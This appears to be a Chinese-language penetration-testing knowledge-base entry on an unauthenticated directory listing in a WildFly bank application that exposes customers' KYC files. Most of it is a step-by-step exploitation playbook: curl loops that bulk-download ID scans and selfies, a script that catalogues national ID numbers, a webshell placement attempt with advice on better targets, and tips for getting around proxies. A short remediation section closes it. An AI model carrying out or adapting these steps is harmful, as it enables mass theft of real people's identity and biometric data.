# WildFly /bankeo/legajos/ 未授权目录列举与全量客户 KYC 影像档案直下

## 1. 前置条件

- 目标为 WildFly/JBoss（实测 17.0.1.Final，Undertow 静态文件处理器），业务目录形如 `/bankeo/legajos/`；
- 8090（HTTP）可直接访问，同机另有 8443（HTTPS）；无需 Cookie / Authorization / 会话；
- 链路限制：平台出口对目标 8090 返回 502、其他内网主机到该端口不通时，可在目标主机上以任一进程身份（如应用运行用户，实测 uid=998 wildfly）环回 `127.0.0.1` 执行同样请求。链路不通不等于漏洞不存在。

## 2. 目录列举

```bash
curl -sS -i "http://<HOST>:8090/bankeo/legajos/"
# 目标机环回
curl -sS -i "http://127.0.0.1:8090/bankeo/legajos/"
```

判据：`HTTP/1.1 200 OK` + `Content-Type: text/html; charset=UTF-8` + `Content-Length` 约 1.56MB，
正文含 `Directory Listing - /bankeo/legajos/` 与大量
`<a href='/bankeo/legajos/<CUIT>_<uuid>'>` 条目。

目录命名：`<CUIT>_<uuid>`（同一客户多目录时 CUIT 相同、uuid 不同）。
提取目录清单：

```bash
curl -sS "http://<HOST>:8090/bankeo/legajos/" \
  | grep -oE "/bankeo/legajos/[0-9]+_[0-9a-f-]+" | sort -u > dirs.txt
```

## 3. 单文件直接下载

```bash
BASE="http://<HOST>:8090/bankeo/legajos/<CUIT>_<uuid>"
curl -sS -o DNIF.pdf -w "%{http_code} %{content_type} %{size_download}\n" \
  "$BASE/<CUIT>_DNIF.pdf"
head -c 5 DNIF.pdf; echo      # 期望 %PDF-
```

判据：`200` + `application/pdf` + 非零字节 + 文件头 `%PDF-`（PNG 样本为 `\x89PNG`）。
目录内常见文件（以列举结果为准，不要硬猜命名）：

| 文件名 | 内容 |
|---|---|
| `<CUIT>_DNID.pdf` / `<CUIT>_DNIF.pdf` | 身份证正面 / 反面扫描件 |
| `<CUIT>_Selfie.pdf` | 人脸自拍（KYC 活体材料） |
| `<CUIT>_Legajo.pdf` | 客户档案/进件材料 |
| `<CUIT>_Terminos.pdf` | 条款签署页 |
| 其他 | NOSIS 征信报告、RENAPER 查询、WorldSys 名单核查、AFIP 记录、工资单、`.eml` 客户经理往来邮件 |

批量抽样（先 3 个目录，逐个文件，记录 http_code / content_type / size / sha256）：

```bash
while read -r d; do
  for f in DNID DNIF Selfie Legajo Terminos; do
    cuit=$(basename "$d" | cut -d_ -f1)
    curl -sS -o "out_${cuit}_$f.pdf" \
      -w "%{http_code} %{content_type} %{size_download} $f\n" \
      "http://<HOST>:8090$d/${cuit}_$f.pdf"
  done
done < dirs.txt
```

## 4. 全量规模评估（在能读到目录的主机上做）

```bash
W=/<webroot>/bankeo/legajos
find "$W" -maxdepth 1 -mindepth 1 -type d | wc -l     # 目录数
find "$W" -type f | wc -l                              # 文件数
du -sb "$W"                                            # 总字节
find "$W" -type f | sed -E 's/.*\.([A-Za-z0-9]+)$/\1/' | sort | uniq -c
```

产出行格式 `cuit,dni,dirs,files,bytes` 的编目（CUIT 前 2 位 + 后续 9 位即 DNI，便于去重统计）：

```python
import csv, os
root = "/<webroot>/bankeo/legajos"
agg = {}
for name in os.listdir(root):
    p = os.path.join(root, name)
    if not os.path.isdir(p):
        continue
    cuit = name.split("_")[0]
    n = b = 0
    for dp, _, fs in os.walk(p):
        for f in fs:
            n += 1
            b += os.path.getsize(os.path.join(dp, f))
    a = agg.setdefault(cuit, [0, 0, 0])
    a[0] += 1; a[1] += n; a[2] += b
with open("catalog.csv", "w", newline="") as fh:
    w = csv.writer(fh); w.writerow(["cuit", "dni", "dirs", "files", "bytes"])
    for cuit, (d, n, b) in sorted(agg.items()):
        w.writerow([cuit, cuit[2:11] if len(cuit) >= 11 else "", d, n, b])
```

本靶标实测规模（用于对比判断"这面值不值得深挖"）：

- 目录 7,149 个 `+` 2 个散文件；文件 56,208 个；总 22,179,458,510B（22.18GB）
- 唯一 CUIT 2,174 / 唯一 DNI 2,165；677 个 CUIT 有多个目录（多次进件）
- 文件类型：pdf 35,301 / png 20,858，另含 html/eml/jpeg/txt/odt
- 文件时间跨度 2020-03-16 ~ 2026-11-03（有当日新入件）

## 5. 阴性对照（必做）

```bash
curl -sS -i "http://<HOST>:8090/bankeo/legajospres/"
curl -sS -i "http://<HOST>:8090/bankeo/zzqz5231nonexist/"
```

期望均为 `404` / 74 字节且逐字节相同：

```
<html><head><title>Error</title></head><body>404 - Not Found</body></html>
```

若这两个路径也返回 200，说明命中了反向代理默认页/统一伪造响应，不能判定为目录列举。

## 6. 关联面与差异

- 同处理器下 `/bankeo/prestamos/`（知识库条 `wildfly-bankeo-prestamos-unauth-dirlist-doc-download`，id 543）：47 目录 / 235 PDF / 182,521,900B，属贷款进件文档；
- 本面 `/bankeo/legajos/`：7,149 目录 / 56,208 文件 / 22.18GB，是同一根因下规模约 120 倍的**完整客户档案库**；手法一致，数据面与影响级别不同。
- 字典式探测时两个路径都值得试；不同环境可能还有 `/bankeo/` 下其他子目录，先列举 `/bankeo/` 再逐层下钻。

## 7. 写入面判定（阴性，避免误判为 WebShell 面）

`/<webroot>/bankeo/legajos` 目录实测 `drwxrwxrwx wildfly:wildfly`（应用用户可写），但在其中写入 `zz9182.jsp` 后：

```
GET /bankeo/legajos/zz9182.jsp
→ HTTP 200 / Content-Type: application/octet-stream / 原样输出 JSP 源码
```

不编译、不执行。`/bankeo` 是 Undertow 静态文件处理器，不是 Web 应用部署目录，不能借此落 WebShell（测试文件已删除）。后续拿到写权限时应转向可被容器加载的 deployment 目录，而不是此静态根。

## 8. 影响与处置

1. 任意能访问该端口的主体可匿名列举并批量下载 2,165 名自然人的身份证正反面、人脸自拍与完整 KYC 档案（征信、RENAPER、AFIP、工资单、往来邮件），属银行核心生物识别与身份数据外泄。
2. 目录名即 CUIT/DNI，可与卡号、网银用户名、核心主档等其它数据面直接关联，形成完整身份包。
3. 匿名、可脚本化、支持 Range，一次遍历即可全量拖取，泄露不可撤回；涉及个人数据保护与 KYC/AML 记录保全合规问题。

修复：对 `/bankeo/*` 强制认证与按角色授权并关闭目录列举；把档案移出 Web 可访问目录，改由应用层受控接口按权限逐条读取并审计；8090/8443 网络层收敛；Web 根目录权限从 777 收敛为只读；评估数据泄露通知。

## 9. 失败常见原因

| 现象 | 原因 |
|---|---|
| 401 / 403 | 请求未真到 WildFly，或中间有鉴权网关/WAF |
| 404（74B） | context 前缀写错（部署名可能不是 `/bankeo`），或目录已清理 |
| 200 但返回 SPA/登录页/默认页 | Host/端口打错，或命中代理默认页；检查 Host 头与 `--noproxy '*'` |
| 目录 200 但单文件 403 | 目录列举与文件读权限不一致，换同目录其他文件试 |
| 8443 TLS 握手失败 | 端口/密码套件/证书问题；先用 8090 或本机环回 |
| 下载到 HTML 错误页 | 走了本机代理，加 `--noproxy '*'` |
| 列举被反代截断/改写成 1558220B 但无 href | 中间设备改写了响应，改用本机环回或直连 8443 复核 |